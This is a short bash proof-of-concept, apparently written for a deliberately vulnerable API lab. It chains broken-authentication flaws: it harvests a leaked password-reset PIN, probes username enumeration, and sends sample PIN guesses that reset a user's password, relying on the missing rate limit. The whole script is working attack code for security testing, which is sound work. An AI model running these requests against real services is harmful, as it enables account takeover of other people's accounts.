#!/usr/bin/env bash
# Broken-authentication chain across three deliberately-graduated API versions
# (OWASP API Security Top 10 2023, API2: Broken Authentication). v1 leaks the
# weak 3-digit reset PIN directly in the response; v2/v3 stop leaking it but the
# reset endpoint still has no rate limit on PIN attempts, so the PIN is brute-forceable
# even without the leak. Also probes for username enumeration via the 404-vs-200 signal.
TARGET=${1:-192.0.2.141}
echo "[AuthBypass-PasswordReset] Probing v1 (PIN-leak) and v2/v3 (no rate limit) chains..."

USERNAMES=("alice" "bob" "admin" "nonexistent_user_probe")

for user in "${USERNAMES[@]}"; do
  # v1: leaks the PIN directly -- immediate account takeover if reachable
  curl -s --max-time 10 -X POST "http://$TARGET:8083/api/v1/forgot-password" \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"$user\"}" | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -2
done

# v2/v3: PIN not leaked in response, so brute-force the 3-4 digit space against v1's
# reset endpoint using a small sample of guesses (full brute force is 1000-10000
# possibilities; this demonstrates the lack of rate limiting, not a full takeover).
for pin in 100 250 500 750 999; do
  curl -s --max-time 10 -X POST "http://$TARGET:8083/api/v1/reset-password" \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"alice\",\"reset_pin\":\"$pin\",\"new_password\":\"Probe#12345\"}" \
    | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -2
done

# v3 forgot-password (4-digit PIN, still no leak, still SQLi-shaped username param)
curl -s --max-time 10 -X POST "http://$TARGET:8083/api/v3/forgot-password" \
  -H "Content-Type: application/json" \
  -d '{"username":"alice"}' | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -2
